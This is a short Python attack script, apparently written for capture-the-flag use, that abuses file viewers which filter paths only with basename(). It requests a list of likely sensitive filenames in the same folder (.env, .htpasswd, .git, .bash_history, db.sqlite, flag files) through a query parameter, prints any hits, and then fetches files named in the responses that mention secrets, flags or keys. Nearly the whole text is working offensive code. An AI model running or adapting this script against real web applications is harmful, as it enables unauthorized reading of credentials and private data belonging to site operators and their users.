"""When a file viewer uses basename(), read the hidden files next to yours.

basename() blocks ../ traversal but not files in the SAME folder: dotfiles,
lock files, temp files and backups that the app keeps beside user data.
This tries a list of likely names through a ?param= viewer and prints hits;
a hit often names the real secret file, which you then request directly.
"""
import re
import sys

import requests

url, param = sys.argv[1], sys.argv[2] if len(sys.argv) > 2 else "file"
NAMES = [".lock", ".htaccess", ".htpasswd", ".env", ".git", ".DS_Store", ".secret", ".flag",
         "flag", "flag.txt", "secret", "secret.txt", "index", ".index", "data.json",
         "session", ".session", "sess", "config", "db.sqlite", "debug.log", "error.log",
         ".bash_history", "README", "~", ".tmp", ".swp"]

s = requests.Session()
s.get(url, timeout=10)                       # get a session cookie first
miss = s.get(url, params={param: "no-such-file-xyz"}, timeout=10).text
for n in NAMES:
    r = s.get(url, params={param: n}, timeout=10)
    if r.text != miss and r.status_code == 200:
        print(f"[+] {n}: {r.text[:300]!r}")
        for ref in set(re.findall(r"[\w.-]*(?:secret|flag|key)[\w.-]*", r.text, re.I)):
            r2 = s.get(url, params={param: ref}, timeout=10)
            if r2.text != miss:
                print(f"    -> {ref}: {r2.text[:300]!r}")
